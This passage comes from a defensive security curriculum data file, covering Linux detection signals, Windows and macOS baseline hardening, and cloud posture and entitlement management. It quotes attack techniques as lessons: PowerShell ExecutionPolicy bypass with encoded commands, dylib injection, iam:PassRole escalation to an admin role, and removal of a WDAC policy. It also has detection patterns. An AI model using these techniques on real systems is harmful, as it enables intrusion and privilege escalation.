        source: "sshd logs in journald / /var/log/auth.log",
        signal:
          "Any `Accepted password` or `Accepted publickey for root` line, which should be impossible after hardening and means config drift. Also alert on more than 20 `Invalid user` or `Failed publickey` lines per source IP per minute.",
        example:
          "`sshd[2841]: Accepted password for deploy from 198.51.100.24 port 51204 ssh2` on a host hardened to `AuthenticationMethods publickey` proves immediate config drift.",
      },
      {
        source: "auditd and log-pipeline health telemetry",
        signal:
          "`auditctl -s` shows `enabled` not equal to 2 or a rising `lost` counter, `type=DAEMON_END` or `CONFIG_CHANGE` records, or no events from a host for more than 5 minutes at the SIEM. These indicate blinding attempts (ATT&CK T1562.012, T1070.002). False positive: planned reboots.",
        example:
          "`type=DAEMON_END msg=audit(1730002311.09:940): op=terminate auid=1004 pid=5512 subj=unconfined res=success` or `auditctl -s` output showing `enabled 0` / `lost 1240`.",
      },
      {
        source: "nftables drop logs and scheduled OpenSCAP / Lynis scans",
        signal:
          "`nft-out-drop` entries to unusual ports (4444, 1337, high random ports) from a server process suggest a reverse shell blocked by egress policy. A drop in OpenSCAP score or a ruleset hash different from the golden image indicates drift.",
        example:
          "Kernel log emits `nft-out-drop IN= OUT=eth0 SRC=10.20.1.15 DST=203.0.113.77 PROTO=TCP SPT=49812 DPT=4444 SYN`, indicating a blocked reverse-shell egress attempt.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Provision an Ubuntu or Rocky Linux VM, run an OpenSCAP CIS Level 1 scan to capture baseline failures, apply SSH/sysctl/nftables/auditd hardening, and re-scan to measure score improvement.",
      tools: ["OpenSCAP (oscap)", "auditd / ausearch", "nftables", "Lynis"],
      verificationSteps: [
        "Run sshd -T | grep -E 'passwordauthentication|permitrootlogin|allowagentforwarding' and confirm all return hardened values.",
        "Run ausearch -k root_cmd_audit after executing sudo id and verify the record logs your original unprivileged auid.",
        "Execute `oscap xccdf eval --profile xccdf_org.ssgproject.content_profile_cis_level1_server --report report.html /usr/share/xml/scap/ssg/content/ssg-<distro>-ds.xml` and confirm zero failures remain in the SSH, firewall, and auditd rule groups.",
        "From a second lab VM, run `ssh -o PubkeyAuthentication=no user@host` (expect `Permission denied (publickey)`) and `nmap -6 -p- <host-ipv6>` (expect only 22/tcp open); before hardening, the password prompt and extra IPv6 ports prove the original weakness.",
      ],
    },
    relatedIds: [68, 70, 98, 101],
  },
  {
    id: 70,
    slug: "70-windows-macos-baseline-hardening",
    stageId: 5,
    title: "Windows & macOS Baseline Hardening & Allowlisting",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Protect boot and disk with cryptographic integrity checks. Keep settings at an approved baseline and fix drift. Allow only signed apps and scripts on Windows and macOS endpoints and servers. This stops LOLBins and commodity malware.",
    mentalModel:
      "Denylist antivirus only knows malware that you recognize. Attackers change their payloads or abuse signed system tools such as PowerShell, mshta, and osascript. Baseline hardening locks the platform trust anchors: BitLocker or FileVault, Secure Boot, SIP, and Gatekeeper. Then only approved apps can run: Windows Defender Application Control (WDAC) on Windows and notarized or MDM-approved apps on macOS. Configuration baselines such as Windows Server 2025 OSConfig fix drift.",
    instantExamples: {
      small:
        "With WDAC enforced, running an unsigned `C:\\Temp\\beacon.exe` is blocked by `CI.dll` (Event ID `3077`) and untrusted PowerShell sessions drop to `ConstrainedLanguage`, rejecting `Add-Type`.",
      tricky:
        "`Set-ExecutionPolicy Restricted` blocks zero attackers because `powershell.exe -ExecutionPolicy Bypass -EncodedCommand <b64>` still runs in `FullLanguage` mode unless WDAC/AppLocker is active.",
    },
    standards: [
      "CIS Controls v8.1 Control 2 & Control 4",
      "CIS Microsoft Windows & Apple macOS Benchmarks",
      "Microsoft Windows Security Baselines / OSConfig",
      "MITRE ATT&CK T1059 / T1218 / T1553",
    ],
    subtopics: [
      {
        title: "Windows Server 2025 OSConfig & Drift Remediation",
        explanation:
          "Windows Server 2025 introduces OSConfig to apply Microsoft-curated security baselines (Domain Controller, Member Server, Workgroup) declaratively and continuously detect and revert configuration drift without fragile manual GPO sprawl.",
        keyMechanism:
          "Desired-state engines periodically reconcile registry, service, and firewall settings against signed baseline definitions.",
        example:
          "After `Set-OSConfigDesiredConfiguration -Scenario SecurityBaseline/WS2025/MemberServer -Default` and `Set-OSConfigDriftControl -State Enabled`, manually re-enabling SMBv1 is automatically reverted on the next 4-hour reconciliation pass.",
      },
      {
        title: "App Control for Business (WDAC) & PowerShell Constrained Language",
        explanation:
          "Windows Defender Application Control (WDAC / App Control for Business) restricts executables, DLLs, drivers, and scripts to trusted publisher certificates or managed installer paths. When WDAC is enforced, PowerShell automatically enters Constrained Language Mode (CLM) for untrusted scripts, blocking .NET/Win32 API reflection abuse.",
        keyMechanism:
          "Code Integrity (CI.dll) verifies kernel-mode and user-mode binary signatures and catalogs before mapping images into memory.",
        example:
          "An enforced WDAC policy trusting only Microsoft + `CorpCodeSigningRoot.cer` allows signed ops scripts to run in `FullLanguage` while forcing an unsigned macro calling `[System.Reflection.Assembly]::Load()` to fail in `ConstrainedLanguage`.",
      },
      {
        title: "macOS SIP, Signed System Volume (SSV) & Gatekeeper",
        explanation:
          "macOS protects core OS binaries via System Integrity Protection (SIP) and cryptographic Signed System Volume seals, while Gatekeeper enforces Apple notarization and Developer ID checks on downloaded apps. Enterprises layer MDM profiles to restrict kernel/system extensions and TCC privacy permissions.",
        keyMechanism:
          "Apple Mobile File Integrity (AMFI) and Gatekeeper validate Mach-O code signatures, notarization tickets, and MDM allowlists before launch.",
        example:
          "Even `sudo touch /System/Library/LaunchDaemons/evil.plist` returns `Operation not permitted` under SIP/SSV, while `spctl --assess -vv /Applications/Unsigned.app` rejects unnotarized downloads with `rejected (source=no usable signature)`.",
      },
      {
        title: "Full-Disk Encryption & DMA Protections (BitLocker / FileVault)",
        explanation:
          "BitLocker (TPM + PIN + Kernel DMA Protection) and FileVault 2 encrypt data at rest against physical theft and cold-boot/Thunderbolt DMA attacks, with recovery keys escrowed securely to Entra ID, Active Directory, or MDM.",
        keyMechanism:
          "Hardware TPM/Secure Enclave seals volume encryption keys to PCR boot measurements and pre-boot authentication secrets.",
        example:
          "Enabling BitLocker TPM+PIN (`manage-bde -protectors -add C: -TPMAndPin`) plus Kernel DMA Protection prevents a thief with a Thunderbolt PCIe DMA device from reading memory or unlocking the drive at pre-boot.",
      },
    ],
    practicalExample: {
      title: "Enforcing WDAC Application Allowlisting & Windows Baseline Controls",
      scenario:
        "A Windows workstation permits arbitrary unsigned binaries from %TEMP% and runs PowerShell in FullLanguage mode, enabling phishing macros or downloaded tools to invoke Win32 APIs directly in memory.",
      vulnerableOrAttack: {
        language: "powershell",
        filename: "insecure-endpoint-check.ps1",
        code: `# Relying on ExecutionPolicy alone is NOT a security boundary:
Set-ExecutionPolicy Restricted -Scope LocalMachine
# Bypassed trivially by an attacker or macro:
# powershell.exe -ExecutionPolicy Bypass -EncodedCommand <base64>

# Verify PowerShell language mode (FullLanguage allows arbitrary Add-Type C# compilation)
$ExecutionContext.SessionState.LanguageMode`,
        annotation:
          "ExecutionPolicy only prevents accidental script clicks; attackers bypass it via -EncodedCommand or -ExecutionPolicy Bypass while retaining FullLanguage .NET access.",
      },
      hardenedOrDefense: {
        language: "powershell",
        filename: "deploy-wdac-and-osconfig.ps1",
        code: `# 1. Apply Windows Server 2025 OSConfig security baseline and continuous drift remediation
Set-OSConfigDesiredConfiguration -Scenario SecurityBaseline/WS2025/MemberServer -Default
Set-OSConfigDriftControl -State Enabled

# 2. Build a multiple-policy App Control for Business (WDAC) policy with Microsoft + LOLBin block rules
$baseXml = ".\\FinalBasePolicy.xml"
Copy-Item "C:\\Windows\\schemas\\CodeIntegrity\\ExamplePolicies\\AllowMicrosoft.xml" .\\BaseMS.xml
Merge-CIPolicy -PolicyPaths .\\BaseMS.xml, .\\RecommendedBlockRules.xml -OutputFilePath $baseXml
Add-SignerRule -FilePath $baseXml -CertificatePath .\\CorpCodeSigningRoot.cer -User -Kernel

# Ensure User-Mode Code Integrity (Option 0) is enabled; remove Audit Mode (Option 3) after validating Event 3076
Set-RuleOption -FilePath $baseXml -Option 0
Set-RuleOption -FilePath $baseXml -Option 3 -Delete
$policyId = ([xml](Get-Content $baseXml)).SiPolicy.PolicyID
ConvertFrom-CIPolicy $baseXml ".\\$policyId.cip"
CiTool --update-policy ".\\$policyId.cip" -json

# 3. Verify WDAC forces untrusted PowerShell sessions into ConstrainedLanguage mode
$ExecutionContext.SessionState.LanguageMode`,
        annotation:
          "Combines OSConfig drift remediation with a multiple-policy WDAC allowlist merging Microsoft's Recommended Block Rules and an internal code-signing cert, deploys the compiled `{PolicyID}.cip` via `CiTool`, and drops untrusted PowerShell into `ConstrainedLanguage` mode.",
      },
      walkthrough: [
        "Deploy OSConfig (Windows Server 2025) or CIS Intune/MDM baselines with drift control enabled so insecure SMB, LLMNR, and firewall settings auto-remediate.",
        "Build an App Control for Business (WDAC) base policy combining `AllowMicrosoft.xml`, Microsoft's Recommended User-Mode and Driver Block Rules, and internal code-signing certificates (`Add-SignerRule`).",
        "Deploy the compiled `{PolicyID}.cip` via `CiTool --update-policy` in Audit Mode (Rule Option 3) while monitoring CodeIntegrity Event IDs `3076`/`3089`, then remove Option 3 and sign the policy for enforcement.",
        "Confirm BitLocker (TPM+PIN + Kernel DMA Protection) on Windows and FileVault + SIP + Gatekeeper notarization enforcement via MDM on macOS.",
      ],
    },
    caveats: [
      {
        title: "Overly Broad Publisher Rules Allow Vulnerable Signed LOLBins",
        detail:
          "Trusting every Microsoft-signed binary without Microsoft's recommended block rules still permits attackers to abuse dual-use binaries like `msbuild.exe` or `certutil.exe`; merge the official Microsoft Vulnerable Driver and User-Mode Blocklists into your WDAC policy.",
        example:
          "Deploying `AllowMicrosoft.xml` without `RecommendedBlockRules.xml` lets an attacker pass a malicious `.csproj` to Microsoft-signed `C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe` and execute inline C# shellcode.",
      },
      {
        title: "Unsigned Legacy Line-of-Business Scripts Break When CLM Activates",
        detail:
          "Switching WDAC to enforce mode forces internal admin scripts into Constrained Language Mode unless they are signed by a trusted internal code-signing certificate.",
        example:
          "A nightly backup PowerShell script calling `New-Object System.Net.WebClient` starts throwing `Cannot create type. Only core types are supported in this language mode` until signed with the enterprise Authenticode cert.",
      },
      {
        title: "Unsigned WDAC Policies Can Be Removed by Local Administrators",
        detail:
          "If Rule Option 6 (`Enabled:Unsigned System Integrity Policy`) remains enabled, an attacker who reaches local Administrator can run `CiTool --remove-policy` or delete `.cip` files; sign production policies with an enterprise PKI certificate and require UEFI Secure Boot, while keeping a signed break-glass supplemental policy ready.",
        example:
          "Leaving Rule Option `6` (`Unsigned System Integrity Policy`) enabled lets an elevated attacker run `CiTool --remove-policy \"{<PolicyID>}\"` and immediately disable application allowlisting.",
      },
      {
        title: "OSConfig Drift Remediation Conflicts with Legacy GPOs",
        detail:
          "Windows Server 2025 OSConfig reconciles local desired state every 4 hours; if a domain Group Policy Object pushes contradictory registry values, the two engines oscillate continuously unless legacy overlapping GPO settings are retired.",
        example:
          "An old domain GPO sets `EnableMulticast = 1` (LLMNR on) every 90 minutes while OSConfig resets it to `0` every 4 hours, triggering endless compliance alerts and Event Log churn.",
      },
    ],
    edgeCases: [
      {
        title: "PowerShell ExecutionPolicy Treated as a Security Control",
        scenario:
          "Blue teams assume `Set-ExecutionPolicy AllSigned` blocks malicious PowerShell, only to see attackers execute encoded commands inline or load scripts via `Get-Content | Invoke-Expression`.",
        mitigation:
          "Treat `ExecutionPolicy` strictly as a safety guardrail and enforce WDAC/AppLocker so Windows Code Integrity transitions untrusted sessions into Constrained Language Mode.",
        example:
          "Even under `Set-ExecutionPolicy AllSigned`, running `Get-Content .\\payload.ps1 | powershell.exe -Command -` or `-ExecutionPolicy Bypass` executes unsigned code in `FullLanguage` mode.",
      },
      {
        title: "macOS TCC Privacy Bypass via Insecure Electron Entitlements",
        scenario:
          "Even with SIP enabled, attackers inject malicious dylibs via `DYLD_INSERT_LIBRARIES` into signed third-party apps that declare `com.apple.security.cs.allow-dyld-environment-variables`, inheriting the host app's Microphone, Camera, or Full Disk Access TCC grants.",
        mitigation:
          "Require Apple Notarization + Hardened Runtime via Gatekeeper, audit app entitlements before allowlisting, and restrict TCC grants centrally via MDM PPPC profiles.",
        example:
          "Launching `DYLD_INSERT_LIBRARIES=/tmp/spy.dylib /Applications/ChatApp.app/Contents/MacOS/ChatApp` against a signed app carrying `com.apple.security.cs.allow-dyld-environment-variables` inherits its Camera and Full Disk Access grants.",
      },
      {
        title: "BitLocker TPM-Only Physical Bus Sniffing",
        scenario:
          "Laptops configured with TPM-only BitLocker automatically release the Volume Master Key at boot without user input, allowing attackers with physical access to sniff the TPM bus.",
        mitigation:
          "Enforce TPM+PIN pre-boot authentication and Kernel DMA Protection on endpoints holding sensitive engineering or executive data.",
        example:
          "With TPM-only BitLocker (`TPM` protector without `PIN`), probing the laptop's discrete SPI TPM bus with a logic analyzer during unattended boot captures the unsealed 256-bit Volume Master Key in seconds.",
      },
    ],
    detection: [
      {
        source: "Windows Event Log (Microsoft-Windows-CodeIntegrity/Operational)",
        signal:
          "Event ID `3076` (audit-mode block) and `3077` (enforced block) for unsigned executables or DLLs, correlated with `3089` (signature metadata). Alert immediately on `3077` blocks originating from `%TEMP%`, `%APPDATA%`, or Office child processes, and on `CiTool --remove-policy` or policy load failures (`3099`/`3100`).",
        example:
          "CodeIntegrity Event `3077`: `Code Integrity determined that a process (\\Device\\HarddiskVolume3\\Windows\\System32\\cmd.exe) attempted to load \\Device\\HarddiskVolume3\\Users\\alice\\AppData\\Local\\Temp\\drop.dll that did not meet the Enterprise signing level requirements`.",
      },
      {
        source: "Windows Event Log (AppLocker/MSI and Script & PowerShell/Operational)",
        signal:
          "Event ID `8028`/`8029` (WDAC script audit/block) and PowerShell Script Block Logging Event `4104` showing `-ExecutionPolicy Bypass`, `Add-Type`, or `[System.Reflection.Assembly]::Load` failing under `ConstrainedLanguage` mode.",
        example:
          "PowerShell Event `4104` logs `Add-Type -TypeDefinition ...` paired with AppLocker Script Event `8029` (`C:\\Users\\alice\\AppData\\Local\\Temp\\stage.ps1 was prevented from running`).",
      },
      {
        source: "macOS Endpoint Security (ESF) / Unified Logs & MDM Compliance",
        signal:
          "`syspolicyd` Gatekeeper rejections, `amfid` code-signature validation failures, `DYLD_INSERT_LIBRARIES` launches targeting apps with weakened hardened-runtime entitlements, or MDM inventory reporting SIP disabled (`csrutil`), FileVault off, or unapproved System Extensions.",
        example:
          "Unified log `syspolicyd: GK performScan: /Users/bob/Downloads/Tool.app rejected (not notarized)` or ESF `ES_EVENT_TYPE_NOTIFY_EXEC` showing `env[\"DYLD_INSERT_LIBRARIES\"]=/tmp/lib.dylib`.",
      },
      {
        source: "OSConfig Drift Telemetry & Endpoint Compliance Scanners",
        signal:
          "`Get-OSConfigDesiredConfiguration` reporting non-compliant baselines (re-enabled SMBv1/LLMNR, disabled Windows Firewall, BitLocker protection suspended) or repeated drift-remediation loops indicating tampering or conflicting GPOs.",
        example:
          "`Get-OSConfigDesiredConfiguration -Scenario SecurityBaseline/WS2025/MemberServer` reports `Status: NonCompliant, Setting: LLMNR/EnableMulticast, Expected: 0, Actual: 1` across three consecutive remediation cycles.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Configure a local Windows 11/Server 2025 VM with a WDAC audit-mode policy using App Control Wizard and `CiTool`, demonstrate that `ExecutionPolicy Restricted` is bypassed in `FullLanguage` mode, then switch WDAC to enforcement and observe Event ID `3077` and `ConstrainedLanguage` blocking `Add-Type`.",
      tools: ["App Control Wizard / CiTool", "Microsoft.OSConfig", "Sysinternals Sigcheck", "MDM Profiles / spctl (macOS)"],
      verificationSteps: [
        "Before enabling WDAC, set `Set-ExecutionPolicy Restricted`, run `powershell.exe -ExecutionPolicy Bypass -Command \"Add-Type -TypeDefinition 'public class T {}'; $ExecutionContext.SessionState.LanguageMode\"`, and confirm it succeeds in `FullLanguage` mode (proving `ExecutionPolicy` is not a boundary).",
        "Deploy the enforced WDAC `.cip` policy via `CiTool --update-policy`, query `Get-CimInstance -Namespace root/Microsoft/Windows/DeviceGuard -ClassName Win32_DeviceGuard`, and verify `UsermodeCodeIntegrityPolicyEnforcementStatus` equals `2` (Enforced).",
        "Re-run the unsigned script and `Add-Type` test in an untrusted PowerShell session, confirming `$ExecutionContext.SessionState.LanguageMode` outputs `ConstrainedLanguage`, `Add-Type` fails with a CLM error, and CodeIntegrity logs Event ID `3077`.",
        "On a lab macOS host, run `csrutil status`, `fdesetup status`, and `spctl --status` to confirm SIP, FileVault, and Gatekeeper assessments are all enabled.",
      ],
    },
    relatedIds: [69, 98, 102, 108],
  },
  {
    id: 71,
    slug: "71-cloud-posture-entitlement-cspm-ciem-dspm-sspm",
    stageId: 5,
    title: "Cloud Posture & Entitlement Management (CSPM, CIEM, DSPM, SSPM)",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "CSPM audits cloud configuration without gaps. CIEM removes excess permissions from human and non-human identities. DSPM finds and classifies sensitive data that the cloud stores. SSPM governs SaaS and OAuth integrations.",
    mentalModel:
      "Teams provision infrastructure, permissions, data copies, and SaaS connectors through APIs. No single person can track all of it by hand. Cloud Security Posture Management (CSPM) finds control-plane drift, such as open buckets and unencrypted volumes. Cloud Infrastructure Entitlement Management (CIEM) removes unused permissions. Non-human identities (NHIs) outnumber people many times over, so CIEM covers them too. Data Security Posture Management (DSPM) records where personal PII or secrets sit, including forgotten snapshots. SaaS Security Posture Management (SSPM) secures SaaS tenants and third-party OAuth grants.",
    instantExamples: {
      small:
        "A CIEM audit replaces `Action: [\"s3:*\", \"iam:PassRole\"]` on `Resource: \"*\"` with `Action: [\"s3:GetObject\"]` on `arn:aws:s3:::corp-analytics-exports/jobs/*`, collapsing account-wide blast radius to one bucket prefix.",
      tricky:
        "A CI role with zero IAM admin policies still achieves full account takeover because it holds `iam:PassRole` on `*` plus `lambda:CreateFunction`, letting it attach an existing admin role to a new function.",
    },
    standards: [
      "CIS Cloud Foundations Benchmarks (AWS / Azure / GCP)",
      "CSA Cloud Controls Matrix (CCM v4)",
      "NIST SP 800-53 (AC-6 Least Privilege, CM-2 Baseline)",
      "OWASP Non-Human Identities (NHI) Top 10",
    ],
    subtopics: [
      {
        title: "CSPM: Continuous Cloud Control-Plane Drift Auditing",
        explanation:
          "CSPM platforms poll cloud APIs and event streams (CloudTrail, Azure Activity Log) to flag configuration drift such as public S3 buckets, unencrypted EBS volumes, disabled flow logs, or wildcard security groups, routing fixes back to Terraform owners.",
        keyMechanism:
          "Continuous API snapshots and event-driven rules evaluate resource JSON state against CIS and custom compliance benchmarks.",
        example:
          "A developer disables S3 Public Access Block on `corp-analytics-exports` during a demo; CSPM catches the CloudTrail `DeleteBucketPublicAccessBlock` event within minutes and opens a remediation PR against Terraform.",
      },
      {
        title: "CIEM: Right-Sizing Human & Non-Human Identities (NHIs)",
        explanation:
          "CIEM correlates granted IAM policies against actual CloudTrail/Access Analyzer usage logs over 30-90 days to strip unused permissions and surface indirect privilege escalation paths across service accounts, CI roles, and cross-account trusts.",
        keyMechanism:
          "Effective-permissions graphs intersect identity policies, resource policies, permission boundaries, and SCPs against observed API call telemetry.",
        example:
          "IAM Access Analyzer inspects 90 days of CloudTrail for `analytics-worker-role` and finds only `s3:GetObject` and `s3:PutObject` used out of 140 granted S3/IAM/KMS actions, generating a 2-action least-privilege policy.",
      },
      {
        title: "DSPM: Sensitive Data Discovery & Shadow Data Governance",
        explanation:
          "DSPM inspects object stores, databases, backups, and data lakes for PII, PCI, PHI, and credentials without relying on manual tagging, linking each sensitive store to its encryption state and identity/public exposure.",
        keyMechanism:
          "Sampling/pattern classifiers (entropy, regex, ML) catalog sensitive datasets across production and non-production snapshots.",
        example:
          "DSPM scans an untagged `s3://dev-temp-2025/dump.parquet` bucket, classifies 180,000 SSNs and credit-card numbers, and links the finding to an unencrypted bucket readable by all 40 developer roles.",
      },
      {
        title: "SSPM: SaaS Configuration & Third-Party OAuth App Control",
        explanation:
          "SSPM monitors SaaS control planes (Microsoft 365, Google Workspace, Salesforce, GitHub, Slack) for disabled SSO/MFA, public share links, and risky user-consented OAuth apps holding persistent API scopes.",
        keyMechanism:
          "SaaS API posture checks audit tenant settings and OAuth token grants against approved application catalogs.",
        example:
          "SSPM flags an unapproved productivity add-in granted `Mail.ReadWrite` and `Files.Read.All` via user consent in Entra ID and revokes its OAuth refresh token across 12 employees.",
      },
    ],
    practicalExample: {
      title: "Replacing Over-Privileged NHI Roles & Public Storage via CIEM/CSPM",
      scenario:
        "A Terraform deployment provisions an analytics worker role with s3:* and iam:PassRole on *, alongside a reporting S3 bucket lacking Public Access Block and KMS encryption.",
      vulnerableOrAttack: {
        language: "hcl",
        filename: "excessive-iam-and-bucket.tf",
        code: `resource "aws_s3_bucket" "analytics_exports" {
  bucket = "corp-analytics-exports"
  # Missing aws_s3_bucket_public_access_block and KMS encryption
}

resource "aws_iam_role_policy" "worker_policy" {
  name = "analytics-worker-broad"
  role = aws_iam_role.worker.id
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{
      Effect   = "Allow"
      Action   = ["s3:*", "iam:PassRole", "kms:Decrypt"]
      Resource = "*"
    }]
  })
}`,
        annotation:
          "Wildcard s3:*, kms:Decrypt, and iam:PassRole on Resource * allow a compromised worker to read every bucket in the account or escalate via privileged service roles.",
      },
      hardenedOrDefense: {
        language: "hcl",
        filename: "least-privilege-ciem-cspm.tf",
        code: `resource "aws_s3_bucket" "analytics_exports" {
  bucket = "corp-analytics-exports"
}

resource "aws_s3_bucket_ownership_controls" "analytics_exports" {
  bucket = aws_s3_bucket.analytics_exports.id
  rule {
    object_ownership = "BucketOwnerEnforced"
  }
}

resource "aws_s3_bucket_public_access_block" "analytics_exports" {
  bucket                  = aws_s3_bucket.analytics_exports.id
  block_public_acls       = true
  block_public_policy     = true
  ignore_public_acls      = true
  restrict_public_buckets = true
}

resource "aws_s3_bucket_server_side_encryption_configuration" "analytics_exports" {
  bucket = aws_s3_bucket.analytics_exports.id
  rule {
    apply_server_side_encryption_by_default {
      sse_algorithm     = "aws:kms"
      kms_master_key_id = aws_kms_key.analytics.arn
    }
    bucket_key_enabled = true
  }
}

resource "aws_iam_role_policy" "worker_policy" {
  name = "analytics-worker-scoped"
  role = aws_iam_role.worker.id
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [
      {
        Effect   = "Allow"
        Action   = ["s3:GetObject", "s3:PutObject"]
        Resource = "\${aws_s3_bucket.analytics_exports.arn}/jobs/*"
      },
      {
        Effect   = "Allow"
        Action   = ["kms:GenerateDataKey", "kms:Decrypt"]
        Resource = aws_kms_key.analytics.arn
        Condition = {
          StringEquals = {
            "kms:ViaService" = "s3.us-east-1.amazonaws.com"
          }
        }
      }
    ]
  })
}`,
        annotation:
          "Disables S3 ACLs (`BucketOwnerEnforced`), enforces S3 Public Access Block and customer-managed KMS encryption, drops `iam:PassRole`, and scopes S3/KMS actions to one prefix and one key constrained via `kms:ViaService`.",
      },
      walkthrough: [
        "Enable cloud-native posture checks (AWS Security Hub / Prowler / Wiz / Prisma) and block S3 public access at both bucket and account levels.",
        "Run IAM Access Analyzer policy generation against 90 days of CloudTrail events to replace wildcard `*` actions with exact observed API calls.",
        "Use DSPM to locate sensitive PII exports copied into dev/staging buckets and purge or isolate them behind scoped KMS keys.",
        "Audit SSPM OAuth grants in Entra ID/Google Workspace and revoke unapproved third-party apps holding broad read/write scopes.",
      ],
    },
    caveats: [
      {
        title: "ClickOps Remediations Immediately Revert on Next Terraform Apply",
        detail:
          "Fixing a CSPM finding directly in the cloud console creates drift against Git IaC state; automated remediation must open PRs against Terraform/Bicep repos or enforce guardrails that reject non-compliant applies.",
        example:
          "An analyst clicks `Block all public access` in the AWS Console on Friday, and Monday's `terraform apply` resets `aws_s3_bucket_public_access_block` back to the insecure repo state.",
      },
      {
        title: "Stripping Permissions Purely from Short Usage Windows Breaks Rare Jobs",
        detail:
          "Automated CIEM right-sizing using only a 14-day window can delete permissions needed by monthly billing, quarterly DR drills, or incident break-glass roles; verify against full business-cycle logs.",
        example:
          "Right-sizing `billing-batch-role` from a 14-day CloudTrail window strips `ses:SendRawEmail`, breaking the monthly invoice run on the 1st of the month.",
      },
      {
        title: "Unbounded DSPM Bucket Scanning Causes API Cost & KMS Throttling Spikes",
        detail:
          "Running full-object DSPM content inspection across petabyte data lakes triggers massive `s3:GetObject` and `kms:Decrypt` request volumes; use stratified sampling, event-driven scanning of newly written prefixes, and same-region scanners to control cost and quota limits.",
        example:
          "Pointing full-object DSPM inspection at a 200M-object KMS-encrypted data lake fires millions of `kms:Decrypt` calls per hour, hitting the account KMS RPS limit and throttling production reads.",
      },
    ],
    edgeCases: [
      {
        title: "NHI Privilege Escalation via iam:PassRole + Compute Creation",
        scenario:
          "A CI/CD role lacks `iam:CreateUser` or `AdministratorAccess`, so naive audits rate it medium risk, yet holding `iam:PassRole` plus `lambda:CreateFunction` allows it to deploy a function carrying an existing admin role and extract secrets.",
        mitigation:
          "Require `iam:PassedToService` and explicit role ARN restrictions on `iam:PassRole`, and attach IAM Permissions Boundaries to all developer/CI roles.",
        example:
          "With only `iam:PassRole` on `*` and `lambda:CreateFunction`/`lambda:InvokeFunction`, an attacker runs `aws lambda create-function --role arn:aws:iam::111122223333:role/OrgAdmin ...` to run code as `OrgAdmin`.",
      },
      {
        title: "Shadow Data Leakage in Unencrypted Dev Snapshots (DSPM)",
        scenario:
          "Production databases enforce strict IAM and private VPC endpoints, but engineers restore production snapshots into lower environments with broad developer read access.",
        mitigation:
          "Use DSPM to detect PII in non-production accounts, automate synthetic anonymization before dev restores, and restrict snapshot sharing via KMS/SCP.",
        example:
          "An engineer runs `aws rds restore-db-instance-from-db-snapshot` from a prod snapshot into `dev-account`, exposing live customer PII to `ReadOnlyDeveloper` roles and unencrypted local exports.",
      },
      {
        title: "Third-Party OAuth Token Persistence Bypassing MFA (SSPM)",
        scenario:
          "Users authorize malicious or over-scoped SaaS integrations via OAuth consent phishing; the attacker retains API access even after password and MFA resets.",
        mitigation:
          "Disable user OAuth consent globally in your IdP, enforce admin consent workflows, and regularly prune stale OAuth refresh tokens via SSPM.",
        example:
          "After resetting a phished user's password and enforcing FIDO2 MFA, an attacker's consented OAuth app keeps polling `GET https://graph.microsoft.com/v1.0/me/messages` using its existing refresh token.",
      },
    ],
    detection: [
      {
        source: "AWS CloudTrail / Azure Activity Log / GCP Cloud Audit Logs",
        signal:
          "Control-plane drift events including `s3:DeleteBucketPublicAccessBlock`, `s3:PutBucketPolicy` granting `Principal: \"*\"`, or `iam:PutRolePolicy`/`iam:AttachRolePolicy` introducing wildcard `*` resources or unconstrained `iam:PassRole`.",
        example:
          "CloudTrail logs `eventName: \"DeleteBucketPublicAccessBlock\"` on `corp-analytics-exports` or `eventName: \"PutRolePolicy\"` containing `\"Action\": [\"s3:*\", \"iam:PassRole\"], \"Resource\": \"*\"`.",
      },
      {
        source: "CIEM & AWS IAM Access Analyzer (External + Unused Access Analyzers)",
        signal:
          "Active external-access findings on S3 buckets, KMS keys, or IAM trust policies; Non-Human Identities (NHIs) holding unused admin actions over 90 days; or static IAM access keys exceeding rotation thresholds (OWASP NHI Top 10).",
        example:
          "Access Analyzer emits `findingType: \"UnusedPermission\"` for `analytics-worker-role` (`kms:Decrypt` unused 94 days) and `findingType: \"ExternalPrincipal\"` on `s3://corp-analytics-exports`.",
      },
      {
        source: "DSPM Classification Alerts & S3 Data Event Logs",
        signal:
          "PII, credentials, or regulated datasets discovered in buckets missing KMS encryption or Public Access Block, or anomalous bulk `s3:GetObject` spikes from an analytics/CI role against sensitive prefixes.",
        example:
          "DSPM alert `SensitiveDataExposed: 42,100 PII records in unencrypted s3://dev-exports` correlated with S3 data log showing 18,400 `GetObject` calls from `ci-runner-role` in 3 minutes.",
      },
      {
        source: "SaaS IdP & SSPM Audit Logs (Entra ID / Google Workspace / GitHub)",
        signal:
          "New `Consent to application` OAuth grants requesting high-impact scopes (`Mail.ReadWrite`, `Files.ReadWrite.All`, `repo`) outside the approved app catalog, or tenant posture drift disabling SSO/MFA.",
        example:
          "Entra ID Audit Log records `operationName: \"Consent to application\"` with `TargetResources: \"PDF-Helper-Free\"` and `Scope: \"Mail.ReadWrite offline_access\"` by a non-admin user.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run Prowler and Cloudsplaining against a local Terraform plan / LocalStack or isolated sandbox AWS account, observe the initial public-bucket and wildcard `iam:PassRole` findings, apply the hardened least-privilege Terraform, and re-verify zero posture and entitlement exposures.",
      tools: ["Prowler", "Cloudsplaining", "AWS IAM Access Analyzer", "Steampipe"],
      verificationSteps: [
        "Run `cloudsplaining scan` and `prowler aws --checks s3_account_level_public_access_blocks` against the unhardened sandbox config to confirm it flags `s3:*`/`iam:PassRole` privilege-escalation risks and missing S3 Public Access Block.",
        "Apply the hardened Terraform config and re-run `prowler aws --checks s3_account_level_public_access_blocks` to confirm `PASS` and KMS encryption enabled.",
        "Generate an IAM Access Analyzer unused-access / external-access report and verify zero active roles retain `s3:*` or `iam:PassRole` on `Resource: \"*\"`.",
        "Review IdP enterprise application logs (or Steampipe SaaS query) to confirm zero user-consented high-privilege OAuth apps exist outside the approved catalog.",
      ],
    },
    relatedIds: [72, 73, 87, 94],
  },
  {
    id: 72,
    slug: "72-cwpp-cnapp-attack-path-analysis",
    stageId: 5,
    title: "Cloud Workload Protection (CWPP) & Attack-Path Analysis (CNAPP)",
    type: "Defensive",
    difficulty: "Advanced",
    summary:
